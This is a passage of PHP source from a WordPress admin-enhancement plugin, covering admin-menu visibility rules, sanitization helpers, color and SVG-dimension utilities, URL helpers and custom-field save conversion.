		return in_array( $menu_url_fragment, $registered_fragments, true );
	}

	/**
	 * Drop submenu visibility rules whose menu_url_fragment is no longer in $menu / $submenu.
	 *
	 * When the registered menu tree is empty (e.g. menu not built yet), rules are left
	 * unchanged to avoid wiping valid data.
	 *
	 * @since 8.9.2
	 *
	 * @param array $rules Decoded custom_submenu_always_hidden rules.
	 * @return array
	 */
	public function prune_orphaned_submenu_visibility_rules__premium_only( $rules ) {
		if ( ! is_array( $rules ) || empty( $rules ) ) {
			return is_array( $rules ) ? $rules : array();
		}

		$registered_fragments = $this->get_registered_admin_menu_url_fragments__premium_only();

		// Menu tree not available — do not prune.
		if ( empty( $registered_fragments ) ) {
			return $rules;
		}

		$pruned_rules = array();

		foreach ( $rules as $rule_id => $rule_info ) {
			if ( ! is_array( $rule_info ) ) {
				continue;
			}

			$menu_url_fragment = isset( $rule_info['menu_url_fragment'] ) ? $rule_info['menu_url_fragment'] : '';

			// Keep incomplete rows; drop only non-empty fragments that left the WP menu tree.
			if ( '' !== $menu_url_fragment
				&& ! $this->menu_url_fragment_is_registered__premium_only( $menu_url_fragment, $registered_fragments )
			) {
				continue;
			}

			$pruned_rules[ $rule_id ] = $rule_info;
		}

		return $pruned_rules;
	}

	/**
	 * Get url fragments of admin menu pages that may always be hidden / restricted by user roles etc
	 * 
	 * @since 5.1.0
	 */
	public function get_url_fragments_of_always_hidden_menu_pages__premium_only() {
		$menu_url_fragments = array();

        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();

		// Get menu URL fragments from always-hidden parent menu items

		if ( array_key_exists( 'custom_menu_always_hidden', $options ) ) {
			$menu_always_hidden = isset( $options['custom_menu_always_hidden'] ) ? $options['custom_menu_always_hidden'] : '';
			$menu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $menu_always_hidden );
		} else {
			$menu_always_hidden = array();
		}
		
		if ( is_array( $menu_always_hidden ) && ! empty( $menu_always_hidden ) ) {
			foreach ( $menu_always_hidden as $hidden_menu_id => $hidden_menu_info ) {
				if ( isset( $hidden_menu_info['always_hide'] ) && $hidden_menu_info['always_hide'] ) {
					if ( isset( $hidden_menu_info['menu_url_fragment'] ) ) {
						$menu_url_fragment = $hidden_menu_info['menu_url_fragment'];					
					} else {
						$menu_url_fragment = '';
					}
					$menu_url_fragments[] = $menu_url_fragment;
				}
			}
		}

		// Get menu URL fragments from always-hidden submenu items

		if ( array_key_exists( 'custom_submenu_always_hidden', $options ) ) {
			$submenu_always_hidden = $options['custom_submenu_always_hidden'];
			$submenu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $submenu_always_hidden );			
		} else {
			$submenu_always_hidden = array();
		}

		// Skip orphaned submenu rules (e.g. Elementor v3 Fonts/Code after v4 menu restructure).
		$registered_fragments = $this->get_registered_admin_menu_url_fragments__premium_only();
		$has_registered_menu_tree = ! empty( $registered_fragments );

		if ( is_array( $submenu_always_hidden ) && ! empty( $submenu_always_hidden ) ) {
			foreach ( $submenu_always_hidden as $hidden_submenu_id => $hidden_menu_info ) {
				if ( isset( $hidden_menu_info['always_hide'] ) && $hidden_menu_info['always_hide'] ) {
					if ( isset( $hidden_menu_info['menu_url_fragment'] ) ) {
						$menu_url_fragment = $hidden_menu_info['menu_url_fragment'];					
					} else {
						$menu_url_fragment = '';
					}

					if ( $has_registered_menu_tree
						&& '' !== $menu_url_fragment
						&& ! $this->menu_url_fragment_is_registered__premium_only( $menu_url_fragment, $registered_fragments )
					) {
						continue;
					}

					$menu_url_fragments[] = $menu_url_fragment;
				}
			}
		}

		// Clean up empty fragments
		if ( is_array( $menu_url_fragments ) && ! empty( $menu_url_fragments ) ) {
			foreach ( $menu_url_fragments as $index => $url_fragment ) {
				if ( empty( $url_fragment ) ) {
					unset( $menu_url_fragments[$index] );
				}
			}			
			// Restart indexing
			$menu_url_fragments = array_values( $menu_url_fragments );
		}

		// Yoast SEO uses different page slugs for admins vs non-admins; restrict both.
		$menu_url_fragments = $this->expand_yoast_seo_url_fragment_aliases__premium_only( $menu_url_fragments );
				
		return $menu_url_fragments;		
	}
	
	/**
	 * Get roles etc for which menu item should be hidden
	 * 
	 * @since 5.1.0
	 */
	public function get_always_hide_for__premium_only( $menu_url_fragment ) {
		global $menu, $submenu;
		
		if ( is_array( $submenu ) ) {
			$submenu_parent_url_fragments = array_keys( $submenu );
		} else {
			$submenu_parent_url_fragments = array();
		}
		
		$always_hide_for = array();

        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();

		// Check against always-hidden parent menu items

		if ( array_key_exists( 'custom_menu_always_hidden', $options ) ) {
			$menu_always_hidden = $options['custom_menu_always_hidden'];
			$menu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $menu_always_hidden );
		} else {
			$menu_always_hidden = array(
				$menu_url_fragment => array(
					'menu_url_fragment'	=> ''
				)
			);
		}

		if ( is_array( $menu_always_hidden ) && ! empty( $menu_always_hidden ) ) {
			foreach( $menu_always_hidden as $menu_id => $menu_info ) {
				if ( isset( $menu_info['menu_url_fragment'] ) ) {
					$hidden_menu_url_fragment = $menu_info['menu_url_fragment'];			
				} else {
					$hidden_menu_url_fragment = '';
				}
				// Yoast SEO: match rules saved under wpseo_dashboard against non-admin page slugs too.
				if ( $this->url_fragments_match_with_yoast_alias__premium_only( $hidden_menu_url_fragment, $menu_url_fragment ) ) {
					if ( isset( $menu_info['always_hide'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_hide'] = $menu_info['always_hide'];
					} else {
						$always_hide_for[$menu_url_fragment]['always_hide'] = false;					
					}
					if ( isset( $menu_info['always_hide_for'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_hide_for'] = $menu_info['always_hide_for'];
					} else {
						$always_hide_for[$menu_url_fragment]['always_hide_for'] = '';
					}
					if ( isset( $menu_info['which_roles'] ) ) {
						$always_hide_for[$menu_url_fragment]['which_roles'] = $menu_info['which_roles'];
					} else {
						$always_hide_for[$menu_url_fragment]['which_roles'] = array();					
					}
					if ( isset( $menu_info['always_show_for_users'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_show_for_users'] = $this->sanitize_user_ids__premium_only( $menu_info['always_show_for_users'] );
					} else {
						$always_hide_for[$menu_url_fragment]['always_show_for_users'] = array();
					}
				}
			}			
		}

		// Check against always-hidden submenu items

		if ( array_key_exists( 'custom_submenu_always_hidden', $options ) ) {
			$submenu_always_hidden = $options['custom_submenu_always_hidden'];
			$submenu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $submenu_always_hidden );
		} else {
			$submenu_always_hidden = array(
				$menu_url_fragment => array(
					'menu_url_fragment'	=> ''
				)
			);
		}
		
		$registered_fragments = $this->get_registered_admin_menu_url_fragments__premium_only();
		$has_registered_menu_tree = ! empty( $registered_fragments );

		if ( is_array( $submenu_always_hidden ) && ! empty( $submenu_always_hidden ) ) {
			foreach( $submenu_always_hidden as $submenu_id => $submenu_info ) {
				if ( isset( $submenu_info['menu_url_fragment'] ) ) {
					$hidden_menu_url_fragment = $submenu_info['menu_url_fragment'];			
				} else {
					$hidden_menu_url_fragment = '';
				}

				// Skip orphaned submenu rules no longer present in the WP menu tree.
				if ( $has_registered_menu_tree
					&& '' !== $hidden_menu_url_fragment
					&& ! $this->menu_url_fragment_is_registered__premium_only( $hidden_menu_url_fragment, $registered_fragments )
				) {
					continue;
				}

				if ( $this->url_fragments_match_with_yoast_alias__premium_only( $hidden_menu_url_fragment, $menu_url_fragment )
					&& ! in_array( $submenu_info['original_menu_id'], $submenu_parent_url_fragments ) // prevent submenu hide settings from overwriting parent menu's settigns
				) {
					if ( isset( $submenu_info['always_hide'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_hide'] = $submenu_info['always_hide'];
					} else {
						$always_hide_for[$menu_url_fragment]['always_hide'] = false;					
					}
					if ( isset( $submenu_info['always_hide_for'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_hide_for'] = $submenu_info['always_hide_for'];
					} else {
						$always_hide_for[$menu_url_fragment]['always_hide_for'] = '';
					}
					if ( isset( $submenu_info['which_roles'] ) ) {
						$always_hide_for[$menu_url_fragment]['which_roles'] = $submenu_info['which_roles'];
					} else {
						$always_hide_for[$menu_url_fragment]['which_roles'] = array();					
					}
					if ( isset( $submenu_info['always_show_for_users'] ) ) {
						$always_hide_for[$menu_url_fragment]['always_show_for_users'] = $this->sanitize_user_ids__premium_only( $submenu_info['always_show_for_users'] );
					} else {
						$always_hide_for[$menu_url_fragment]['always_show_for_users'] = array();
					}
				}
			}			
		}
		
		return $always_hide_for;
	}
	
	/**
	 * Transform menu item's ID
	 * 
	 * @since 5.1.0
	 */
	public function transform_menu_item_id( $menu_item_id ) {

		// Transform e.g. edit.php?post_type=page ==> edit__php___post_type____page
		$menu_item_id_transformed = str_replace( array( ".", "?", "=/", "=", "&", "/", ";" ), array( "__", "___", "_______", "____", "_____", "______", "________" ), $menu_item_id );
		
		return $menu_item_id_transformed;
		
	}

	/**
	 * Transform menu item's ID
	 * 
	 * @since 5.1.0
	 */
	public function restore_menu_item_id( $menu_item_id_transformed ) {

		// Transform e.g. edit__php___post_type____page ==> edit.php?post_type=page
		$menu_item_id = str_replace( array( "________", "_______", "______", "_____", "____", "___", "__"  ), array( ";", "=/", "/", "&", "=", "?", "."  ), $menu_item_id_transformed );
		
		return $menu_item_id;
		
	}

	/**
	 * Whether a global $menu row should be omitted as a user-deleted built-in separator (AMO / live menu).
	 *
	 * ASE Pro-added spacers reuse separator* slugs but use class "additional-separator"; they must not be treated as deleted.
	 *
	 * @since 8.8.2
	 *
	 * @param array $menu_info                Single global $menu item.
	 * @param array $deleted_separators_array Parsed custom_menu_deleted_separators list.
	 * @return bool True when this row is a deleted core separator and must be skipped.
	 */
	public function is_deleted_builtin_separator_menu_row__premium_only( $menu_info, $deleted_separators_array ) {
		if ( ! is_array( $deleted_separators_array ) || empty( $deleted_separators_array ) ) {
			return false;
		}
		if ( ! isset( $menu_info[2] ) ) {
			return false;
		}
		if ( ! in_array( $menu_info[2], $deleted_separators_array, true ) ) {
			return false;
		}
		$classes = isset( $menu_info[4] ) ? $menu_info[4] : '';
		if ( false !== strpos( $classes, 'additional-separator' ) ) {
			return false;
		}

		return true;
	}

	/**
	 * Load Dashicons library HTML via AJAX (Admin Menu Organizer and Admin Bar Custom Elements icon pickers).
	 *
	 * @since 7.8.8
	 */
	public function load_icon_library__premium_only() {

		// Verify nonce for security
		if ( ! isset( $_REQUEST['nonce'] ) || ! check_ajax_referer( 'load-icon-library-nonce', 'nonce', false ) ) {
			wp_send_json_error( array( 'message' => __( 'Security check failed.', 'admin-site-enhancements' ) ) );
			return;
		}

		// Check user capabilities
		if ( ! current_user_can( 'manage_options' ) ) {
			wp_send_json_error( array( 'message' => __( 'You do not have permission to perform this action.', 'admin-site-enhancements' ) ) );
			return;
		}

		// Buffer output from including the icon library file
		ob_start();

		$icon_library_path = ASENHA_PATH . 'assets/premium/img/menu-icons.php';

		if ( file_exists( $icon_library_path ) ) {
			include $icon_library_path;
			$html = ob_get_clean();
			wp_send_json_success( array( 'html' => $html ) );
		} else {
			ob_end_clean();
			wp_send_json_error( array( 'message' => __( 'Icon library file not found.', 'admin-site-enhancements' ) ) );
		}
	}
	
	/**
	 * Sanitize array with string values
	 * 
	 * @since 5.1.0
	 */
	public function sanitize_array__premium_only( $input ) {
		$output = array();
		foreach ( $input as $key => $value ) {
			$output[$key] = sanitize_text_field( $value );
		}
		return $output;
	}
	
	/**
	 * Sanitize a rewrite slug that may contain path segments separated by `/`.
	 *
	 * Each segment is sanitized with sanitize_title(); empty segments are dropped.
	 * Example: Music/Genre/ → music/genre
	 *
	 * @since 8.9.1
	 *
	 * @param string $slug Raw rewrite slug from form input.
	 * @return string Sanitized rewrite slug path.
	 */
	public function sanitize_rewrite_slug_path__premium_only( $slug ) {
		$slug = strtolower( trim( (string) $slug ) );
		$slug = trim( $slug, '/' );

		if ( '' === $slug ) {
			return '';
		}

		$segments = explode( '/', $slug );
		$sanitized_segments = array();

		foreach ( $segments as $segment ) {
			$segment = sanitize_title( str_replace( ' ', '_', trim( $segment ) ) );

			if ( '' !== $segment ) {
				$sanitized_segments[] = $segment;
			}
		}

		return implode( '/', $sanitized_segments );
	}

	/**
	 * Sanitize text input and update post meta with it
	 * 
	 * @since 5.1.0
	 */
	public function update_post_meta_after_sanitization__premium_only( $post_id, $key, $sanitization_method, $default_value = '' ) {

		if ( $sanitization_method == 'sanitize_text_field' ) {
			$$key = isset( $_POST[$key] ) ? sanitize_text_field( trim( $_POST[$key] ) ) : $default_value;
		} elseif ( $sanitization_method == 'sanitize_textarea_field' ) {
			$$key = isset( $_POST[$key] ) ? sanitize_textarea_field( trim( $_POST[$key] ) ) : $default_value;
		} elseif ( $sanitization_method == 'sanitize_checkbox' ) {
			$$key = ( isset( $_POST[$key] ) && 'on' == $_POST[$key] ) ? true : false;
		} elseif ( $sanitization_method == 'sanitize_title' ) {
			$$key = isset( $_POST[$key] ) ? sanitize_title( str_replace( ' ', '_', trim( $_POST[$key] ) ) ) : $default_value;	
		} elseif ( $sanitization_method == 'sanitize_title_underscore' ) {
			$$key = isset( $_POST[$key] ) ? sanitize_title( strtolower( str_replace( ' ', '_', trim( $_POST[$key] ) ) ) ) : $default_value;	
		} elseif ( $sanitization_method == 'sanitize_rewrite_slug_path' ) {
			$$key = isset( $_POST[$key] ) ? $this->sanitize_rewrite_slug_path__premium_only( $_POST[$key] ) : $default_value;
		} elseif ( $sanitization_method == 'sanitize_array' ) {
			$$key = ( isset( $_POST[$key] ) ) ? $this->sanitize_array__premium_only( $_POST[$key] ) : $default_value;
		}

		update_post_meta( 
			$post_id, 
			$key, 
			$$key 
		);
	}

	/**
	 * Sanitize hexedecimal numbers used for colors
	 *
	 * @link https://plugins.trac.wordpress.org/browser/bm-custom-login/trunk/bm-custom-login.php
	 * @param string $color Hex number to sanitize.
	 * @return string
	 */
	public function sanitize_hex_color( $color ) {

		if ( '' === $color ) {
			return '';
		}

		// Make sure the color starts with a hash.
		$color = '#' . ltrim( $color, '#' );

		// 3 or 6 hex digits, or the empty string.
		if ( preg_match( '|^#([A-Fa-f0-9]{3}){1,2}$|', $color ) ) {
			return $color;
		}

		return null;

	}

	/**
	 * Get the post ID of the most recent post in a custom post type
	 * 
	 * @since 6.4.1
	 */
	public function get_most_recent_post_id( $post_type ) {

	    $args = array(
	        'post_type'      => $post_type,
	        'posts_per_page' => 1,
	        'orderby'        => 'date',
	        'order'          => 'DESC',
	    );

	    $query = new WP_Query( $args );

	    if ( $query->have_posts() ) {
	        $query->the_post();
	        $post_id = get_the_ID();
	        wp_reset_postdata();
	        return $post_id;
	    }

	    return 0; // Return 0 if no posts found
		
	}

	/**
	 * Extended ruleset for wp_kses() that includes SVG tag and it's children
	 * 
	 * @since 6.8.3
	 */
	public function get_kses_extended_ruleset() {
	    $kses_defaults = wp_kses_allowed_html( 'post' );

	    // For SVG icons
		$svg_args = array(
		    'svg'   => array(
		        'class'				=> true,
		        'aria-hidden'		=> true,
		        'aria-labelledby'	=> true,
		        'role'				=> true,
		        'xmlns'				=> true,
		        'width'				=> true,
		        'height'			=> true,
		        'viewbox'			=> true,
		        'viewBox'			=> true,
		    ),
		    'g'     => array( 
		    	'fill' 				=> true,
		    	'fill-rule' 		=> true,
		        'stroke'			=> true,
		        'stroke-width'		=> true,
		        'stroke-linejoin'	=> true,
		        'stroke-linecap'	=> true,
		    ),
		    'title' => array( 'title' => true ),
		    'path'  => array( 
		        'd'					=> true,
		        'fill'				=> true,
		        'stroke'			=> true,
		        'stroke-width'		=> true,
		        'stroke-linejoin'	=> true,
		        'stroke-linecap'	=> true,
		    ),
		    'rect'	=> array(
		    	'width'				=> true,
		    	'height'			=> true,
		    	'x'					=> true,
		    	'y'					=> true,
		    	'rx'				=> true,
		    	'ry'				=> true,
		    	'fill' 				=> true,
		        'stroke'			=> true,
		        'stroke-width'		=> true,
		        'stroke-linejoin'	=> true,
		        'stroke-linecap'	=> true,
		    ),
		    'circle' => array(
		    	'cx'				=> true,
		    	'cy'				=> true,
		    	'r'					=> true,
		        'stroke'			=> true,
		        'stroke-width'		=> true,
		        'stroke-linejoin'	=> true,
		        'stroke-linecap'	=> true,
		    ),
		);

	    $kses_with_extras = array_merge( $kses_defaults, $svg_args );
	    
	    // For embedded PDF viewer
	    $style_script_args = array(
	    	'style'		=> true,
	    	'script'	=> array(
	    		'src'	=> true,
	    	),
	    );
	    
	    return array_merge( $kses_with_extras, $style_script_args );
	}
	
	/**
	 * Get the singular label from a $post object
	 * 
	 * @since 6.9.3
	 */
	function get_post_type_singular_label( $post ) {
		$post_type_singular_label = '';
		
        if ( property_exists( $post, 'post_type' ) ) {
			$post_type_object = get_post_type_object( $post->post_type );
			if ( is_object( $post_type_object ) && property_exists( $post_type_object, 'label' ) ) {
				$post_type_singular_label = $post_type_object->labels->singular_name;		
			}
        }
        
        return $post_type_singular_label;
	}
	
	function is_in_block_editor() {
	    $current_screen = get_current_screen();

	    if ( method_exists( $current_screen, 'is_block_editor' ) && $current_screen->is_block_editor() ) {
	    	return true;
	    } else {
	    	return false;
	    }		
	}

    /**
     * Check if WooCommerce is active
     * 
     * @since 6.9.9
     */
    public function is_woocommerce_active() {
        
        if ( function_exists( 'is_plugin_active' ) && is_plugin_active( 'woocommerce/woocommerce.php' )) {
            return true;
        } else {
            return false;            
        }

    }
    
    /**
     * Convert HEX color to RGBA
     * 
     * @link https://stackoverflow.com/a/31934345
     * @since 7.0.0
     */
    public function hex_to_rgba( $hex, $alpha = false ) {
		$hex      = str_replace( '#', '', trim( $hex ) );
		$length   = strlen( $hex);
		$rgb['r'] = hexdec( $length == 6 ? substr( $hex, 0, 2 ) : ( $length == 3 ? str_repeat( substr( $hex, 0, 1), 2 ) : 0 ) );
		$rgb['g'] = hexdec( $length == 6 ? substr( $hex, 2, 2 ) : ( $length == 3 ? str_repeat( substr( $hex, 1, 1), 2 ) : 0 ) );
		$rgb['b'] = hexdec( $length == 6 ? substr( $hex, 4, 2 ) : ( $length == 3 ? str_repeat( substr( $hex, 2, 1), 2 ) : 0 ) );
		if ( false !== $alpha ) {
			$rgb['a'] = $alpha;
		}
		// Return array of r, g, b and a
		// return $rgb;

		// Return rgb(255,255,255) or rgba(255,255,255,.5)
		return implode ( array_keys( $rgb ) ) . '(' . implode( ', ', $rgb ) . ')';
	}

	/**
	 * Increases or decreases the brightness of a color by a percentage of the current brightness.
	 *
	 * @param   string  $hex        Supported formats: `#FFF`, `#FFFFFF`, `FFF`, `FFFFFF`
	 * @param   float   $adjustment_percentage  A number between -1 and 1. E.g. 0.3 = 30% lighter; -0.4 = 40% darker.
	 *
	 * @return  string
	 *
	 * @link 	https://stackoverflow.com/a/54393956
	 * @author  maliayas
	 */
	function adjust_bnrightness( $hex, $adjustment_percentage ) {
	    $hex = ltrim( $hex, '#' );

	    if ( strlen( $hex ) == 3 ) {
	        $hex = $hex[0] . $hex[0] . $hex[1] . $hex[1] . $hex[2] . $hex[2];
	    }

	    $hex = array_map( 'hexdec', str_split( $hex, 2 ) );

	    foreach ( $hex as & $color ) {
	        $adjustableLimit = $adjustment_percentage < 0 ? $color : 255 - $color;
	        $adjustAmount = ceil( $adjustableLimit * $adjustment_percentage );

	        $color = str_pad( dechex( $color + $adjustAmount ), 2, '0', STR_PAD_LEFT );
	    }

	    return '#' . implode( $hex );
	}
	
	/**
	 * Detect if a color is light or dark
	 * 
	 * @link https://stackoverflow.com/a/12228730
	 * @since 7.0.0
	 */
	public function is_color_dark( $hex ) {
		$hex = str_replace( '#', '', trim( (string) $hex ) );

		if ( 3 === strlen( $hex ) ) {
			$hex = $hex[0] . $hex[0] . $hex[1] . $hex[1] . $hex[2] . $hex[2];
		}

		if ( 6 !== strlen( $hex ) || ! ctype_xdigit( $hex ) ) {
			return true;
		}

		$r = hexdec( substr( $hex, 0, 2 ) );
		$g = hexdec( substr( $hex, 2, 2 ) );
		$b = hexdec( substr( $hex, 4, 2 ) );

		$lightness = ( max( $r, $g, $b ) + min( $r, $g, $b ) ) / 510.0; // HSL algorithm

		return $lightness <= 0.8;
	}
	
	/**
	 * Return SVG for small triangle in place of using &#9654; HTMl character
	 * which may be converted to emoticon by the browser or app
	 * 
	 * @since 7.2.0
	 */
	public function get_svg_triangle() {
		return '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" viewBox="0 0 16 16"><path fill="currentColor" d="M14.222 6.687a1.5 1.5 0 0 1 0 2.629l-10 5.499A1.5 1.5 0 0 1 2 13.5V2.502a1.5 1.5 0 0 1 2.223-1.314z"/></svg>';
	}

	/**
	 * Get intrinsic width/height dimensions from a local SVG file.
	 *
	 * Some SVGs use percentage width/height attributes (e.g. width="100%" height="100%").
	 * In those cases, a correct aspect ratio should be derived from the viewBox instead.
	 *
	 * @since 9.2.0
	 *
	 * @param string $svg_path Absolute path to a local SVG file.
	 * @return array{width:int,height:int} Intrinsic dimensions if known, otherwise 0/0.
	 */
	public function get_svg_intrinsic_dimensions_from_file( $svg_path ) {
		$dims = array(
			'width'  => 0,
			'height' => 0,
		);

		$svg_path = (string) $svg_path;
		if ( '' === $svg_path ) {
			return $dims;
		}

		$ext = strtolower( (string) pathinfo( $svg_path, PATHINFO_EXTENSION ) );
		if ( 'svg' !== $ext ) {
			return $dims;
		}

		if ( ! file_exists( $svg_path ) ) {
			return $dims;
		}

		// Safely parse SVG XML without allowing network access.
		$prev_internal_errors = libxml_use_internal_errors( true );
		$svg                 = simplexml_load_file( $svg_path, 'SimpleXMLElement', LIBXML_NONET | LIBXML_NOCDATA );
		libxml_clear_errors();
		libxml_use_internal_errors( $prev_internal_errors );

		if ( false === $svg ) {
			return $dims;
		}

		$attributes = $svg->attributes();

		$width_raw  = isset( $attributes->width ) ? trim( (string) $attributes->width ) : '';
		$height_raw = isset( $attributes->height ) ? trim( (string) $attributes->height ) : '';
		$view_box   = isset( $attributes->viewBox ) ? trim( (string) $attributes->viewBox ) : '';

		$length_dims = $this->parse_svg_width_height_pair( $width_raw, $height_raw );
		if ( $length_dims['width'] > 0 && $length_dims['height'] > 0 ) {
			return $length_dims;
		}

		$vb_dims = $this->parse_svg_viewbox_dimensions( $view_box );
		if ( $vb_dims['width'] > 0 && $vb_dims['height'] > 0 ) {
			return $vb_dims;
		}

		return $dims;
	}

	/**
	 * Parse SVG width/height attributes when both values are absolute lengths.
	 *
	 * If either value is percentage-based (contains "%") or otherwise not parseable as an
	 * absolute length, return 0/0 so callers can fall back to viewBox.
	 *
	 * @since 9.2.0
	 *
	 * @param string $width_raw  Raw `width` attribute value.
	 * @param string $height_raw Raw `height` attribute value.
	 * @return array{width:int,height:int}
	 */
	private function parse_svg_width_height_pair( $width_raw, $height_raw ) {
		$dims = array(
			'width'  => 0,
			'height' => 0,
		);

		$width_raw  = (string) $width_raw;
		$height_raw = (string) $height_raw;

		if ( '' === $width_raw || '' === $height_raw ) {
			return $dims;
		}

		// Percentage sizes are not intrinsic dimensions.
		if ( false !== strpos( $width_raw, '%' ) || false !== strpos( $height_raw, '%' ) ) {
			return $dims;
		}

		$width_parsed  = $this->parse_svg_absolute_length_value( $width_raw );
		$height_parsed = $this->parse_svg_absolute_length_value( $height_raw );

		if ( empty( $width_parsed['value'] ) || empty( $height_parsed['value'] ) ) {
			return $dims;
		}

		// Require matching units (treat empty as px) to avoid having to convert.
		$width_unit  = isset( $width_parsed['unit'] ) ? (string) $width_parsed['unit'] : '';
		$height_unit = isset( $height_parsed['unit'] ) ? (string) $height_parsed['unit'] : '';

		if ( $width_unit !== $height_unit ) {
			return $dims;
		}

		$w = (float) $width_parsed['value'];
		$h = (float) $height_parsed['value'];

		if ( $w <= 0 || $h <= 0 ) {
			return $dims;
		}

		$dims['width']  = (int) round( $w );
		$dims['height'] = (int) round( $h );

		return $dims;
	}

	/**
	 * Parse SVG viewBox dimensions.
	 *
	 * @since 9.2.0
	 *
	 * @param string $view_box Raw `viewBox` attribute value.
	 * @return array{width:int,height:int}
	 */
	private function parse_svg_viewbox_dimensions( $view_box ) {
		$dims = array(
			'width'  => 0,
			'height' => 0,
		);

		$view_box = trim( (string) $view_box );
		if ( '' === $view_box ) {
			return $dims;
		}

		$parts = preg_split( '/[\s,]+/', $view_box );
		if ( ! is_array( $parts ) ) {
			return $dims;
		}

		$parts = array_values( array_filter( $parts, 'strlen' ) );
		if ( count( $parts ) < 4 ) {
			return $dims;
		}

		$vb_w = floatval( $parts[2] );
		$vb_h = floatval( $parts[3] );

		if ( $vb_w <= 0 || $vb_h <= 0 ) {
			return $dims;
		}

		$dims['width']  = (int) round( $vb_w );
		$dims['height'] = (int) round( $vb_h );

		return $dims;
	}

	/**
	 * Parse an SVG length attribute as an absolute value and unit.
	 *
	 * Supports unitless values and common absolute units used in SVG. Percentage values
	 * are rejected earlier by the caller.
	 *
	 * @since 9.2.0
	 *
	 * @param string $raw Raw attribute value.
	 * @return array{value:float,unit:string}|array{} Empty array if not parseable.
	 */
	private function parse_svg_absolute_length_value( $raw ) {
		$raw = trim( (string) $raw );
		if ( '' === $raw ) {
			return array();
		}

		if ( ! preg_match( '/^\s*([0-9]*\.?[0-9]+)\s*(px|pt|pc|mm|cm|in|q)?\s*$/i', $raw, $matches ) ) {
			return array();
		}

		$value = floatval( $matches[1] );
		if ( $value <= 0 ) {
			return array();
		}

		$unit = isset( $matches[2] ) ? strtolower( (string) $matches[2] ) : '';

		// Normalize empty unit to px (SVG/CSS default).
		if ( '' === $unit ) {
			$unit = 'px';
		}

		return array(
			'value' => $value,
			'unit'  => $unit,
		);
	}
	
	/**
	 * Get an image URL from an ASE setting field, which could be an internal relative URL or an external URL
	 * 
	 * @since 7.2.1
	 */
	public function get_image_url( $ase_settings_field_name ) {
        $options = get_option( ASENHA_SLUG_U, array() );
        
        if ( isset( $options[$ase_settings_field_name] ) ) {
            if ( false === strpos( $options[$ase_settings_field_name], 'http' ) 
            	&& false !== strpos( $options[$ase_settings_field_name], '/uploads/' ) 
        	) {
                $logo_image = content_url() . $options[$ase_settings_field_name];
            } else {
                // $maybe_valid_url = filter_var( $options['admin_logo_image'], FILTER_SANITIZE_URL );
                $maybe_valid_url = sanitize_url( $options[$ase_settings_field_name], array( 'http', 'https' ) );
                if ( false !== filter_var( $maybe_valid_url, FILTER_VALIDATE_URL ) ) {
                    $logo_image = $maybe_valid_url;
                } else {
                    $logo_image = '';
                }
            }            
        } else {
            $logo_image = '';
        }
        
        return $logo_image;
	}

	/**
	 * Get current URL, without query parameters and without trailing slash
	 * e.g. https://www.site.com/some-page
	 *
	 * @return string
	 */
	public function get_current_url() {
		$output = '';
		$url = ( is_ssl() ? 'https://' : 'http://' ) . sanitize_text_field( $_SERVER['HTTP_HOST'] ) . sanitize_text_field( $_SERVER['REQUEST_URI'] );
		$url_parts = explode( '?', $url, 2 ); // limit to max of 2 elements with last element containing the rest of the string
		if ( isset( $url_parts[0] ) ) {
			$output = trim( $url_parts[0], '/' );
		}

		return $output ? urldecode( $output ) : '/';
	}
	
	/**
	 * Get full URL, with query parameters
	 * e.g. https://www.site.com/some-page?param=value
	 * 
	 * @link https://stackoverflow.com/a/6768831
	 * @since 7.8.18
	 */
	public function get_full_url() {
		$full_url = (empty($_SERVER['HTTPS']) ? 'http' : 'https') . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
		
		return $full_url;
	}
	
	/**
	 * Get array of elements with value of true
	 * 
	 * @since 7.6.10
	 */
	public function get_array_of_keys_with_true_value( $array_with_true_false_values ) {
		$array_of_keys_with_true_value = array();

        if ( is_array( $array_with_true_false_values ) && count( $array_with_true_false_values ) > 0 ) {
            foreach ( $array_with_true_false_values as $key => $value ) {
                if ( $value ) {
                    $array_of_keys_with_true_value[] = $key;
                }
            }            
			return $array_of_keys_with_true_value;
        } else {
        	return array(); // default, empty array	
        }
		
	}

	/**
	 * Convert ASE raw custom field values to a format to use for saving / updating via CFG()->save()
	 * 
	 * @since 7.8.3
	 */
	public function convert_ase_cf_raw_values_to_cfg_save_format__premium_only( $cf_raw_values, $all_cf_info ) {
        $field_data = array();
        foreach ( $cf_raw_values as $cf_key => $cf_value ) {
            $field_type = $all_cf_info[$cf_key]['type'];
            if ( $field_type != 'repeater' ) {
                // Non-repeater fields
                $field_data[$all_cf_info[$cf_key]['id']]['value'] = $cf_value;
            } else {
                // This is a repeater field. Value is an associative array.
                // We need to convert it to a format for /includes/premium/custom-content/cfgroup/includes/form.php >> init() >> CFG()->save()
                $cf_value_converted = $this->convert_repeater_get_cf_value_to_cfg_save_format__premium_only( $cf_value, $all_cf_info );

                $field_data[$all_cf_info[$cf_key]['id']] = $cf_value_converted;
            }
        }
        
        return $field_data;
	}
	
	/**
	 * Convert get_cf() value of a repater field into $field_data format for 
	 * /includes/premium/custom-content/cfgroup/includes/form.php >> init() >> CFG()->save()
	 * Support repeater field that contains nested repeater / repeater sub-field one-level down
	 * 
	 * @since 7.8.3
	 */
	public function convert_repeater_get_cf_value_to_cfg_save_format__premium_only( $cf_value, $all_cf_info ) {
        $cf_value_processed = array();
        
        foreach ( $cf_value as $key => $value ) {
            foreach ( $value as $k => $v ) {
                if ( 'repeater' != $all_cf_info[$k]['type'] ) {
                    // Non-repeater sub-fields
                    if ( is_array( $v ) ) {
                    	// Sub-ield types: radio | select | checkbox | hyperlink | relationship | term | user
	                    $cf_value_processed[$key][$all_cf_info[$k]['id']]['value'] = $v;
                    } else {
                    	// Other sub-field types that has string value
